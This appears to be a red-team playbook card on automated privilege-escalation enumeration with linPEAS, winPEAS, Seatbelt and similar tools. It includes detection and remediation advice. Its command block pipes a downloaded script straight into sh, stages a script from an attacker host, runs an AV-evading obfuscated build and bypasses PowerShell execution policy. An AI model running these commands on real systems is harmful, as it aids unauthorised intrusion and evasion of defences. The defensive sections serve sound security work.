---
id: PE-AUTOMATED-ENUM
title: "Automated Privilege-Escalation Enumeration (linPEAS/winPEAS)"
category: privilege-escalation
attack: ["T1082", "T1057", "T1518.001"]
platforms: ["linux", "windows"]
tags: ["linpeas", "winpeas", "enumeration", "seatbelt"]
tools: ["linpeas", "winpeas", "seatbelt", "privesccheck", "linenum"]
risk: high
---
# Automated Privilege-Escalation Enumeration (linPEAS/winPEAS)

> **ATT&CK:** T1082, T1057, T1518.001 · **Category:** Privilege Escalation · **Platforms:** linux, windows · **OPSEC risk:** high

## Overview

linPEAS/winPEAS (PEASS-ng) and peers such as Seatbelt, PrivescCheck and LinEnum automate local host enumeration, surfacing SUID/sudo/cron/capability issues, writable services, credentials, misconfigurations and kernel/version info, and colour-code likely escalation paths. They are the fastest way to triage a freshly compromised host but are deliberately exhaustive, so they are used when stealth is not the priority or after detection risk is accepted.

## Commands

```bash
# Download and run linPEAS in memory (no disk write) on Linux.
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
# Stage over your own HTTP server, run all checks, and save output for review.
wget http://<LHOST>/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh && /tmp/linpeas.sh -a | tee /tmp/lp.txt
# Windows enumeration; the _ofs obfuscated build reduces AV signature hits.
.\winPEASx64.exe; .\winPEASany_ofs.exe
# C# host-survey covering privesc-relevant checks on Windows.
Seatbelt.exe -group=all
# PowerShell Windows privesc audit with extended checks.
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended"
# Alternative thorough Linux enumeration (thorough mode).
./LinEnum.sh -t
```

## Detection & OPSEC

Extremely noisy. These scripts run hundreds to thousands of commands and file reads in seconds, producing a burst of process-creation events (auditd execve, Sysmon Event ID 1 / Security 4688 with command lines) and recursive filesystem access. winPEAS and PowerShell tooling are heavily signatured by AV/EDR (AMSI often blocks them), and the curl/wget fetch from github.com or a raw host is a clear network IOC. A SOC sees a textbook recon spike; prefer targeted manual enumeration in monitored environments.

## Remediation

Run EDR/AV with up-to-date PEASS-ng/Seatbelt signatures and keep AMSI enabled to block in-memory PowerShell variants. Enable command-line process auditing (Sysmon + Security 4688 with command line, or auditd execve) and alert on rapid high-volume process spawning and recursive recon patterns. Apply egress filtering so hosts cannot pull tooling from GitHub/raw endpoints, and enforce application allowlisting (WDAC/AppLocker) to stop unsigned enumeration binaries.

## References

- https://github.com/peass-ng/PEASS-ng
- https://attack.mitre.org/techniques/T1082/
- https://github.com/GhostPack/Seatbelt

